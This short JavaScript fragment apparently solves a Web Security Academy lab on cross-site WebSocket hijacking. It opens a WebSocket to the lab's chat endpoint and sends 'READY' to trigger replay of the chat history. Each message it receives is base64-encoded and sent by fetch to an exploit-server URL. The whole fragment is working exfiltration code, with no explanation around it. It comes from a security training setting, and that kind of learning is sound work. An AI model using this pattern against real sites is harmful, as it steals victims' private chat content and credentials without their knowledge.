           let newWebSocket = new WebSocket("wss://0a93002e045ae4fb80244ea300ef0021.web-security-academy.net/chat");

            newWebSocket.onopen = function (evt) {
                newWebSocket.send("READY");
                res(newWebSocket);
            }

            newWebSocket.onmessage = function (evt) {
                var message = evt.data;
                fetch("https://exploit-0aaf00650490e4be80ce4dba0104009c.exploit-server.net/exploit?message=" + btoa(message))
            }

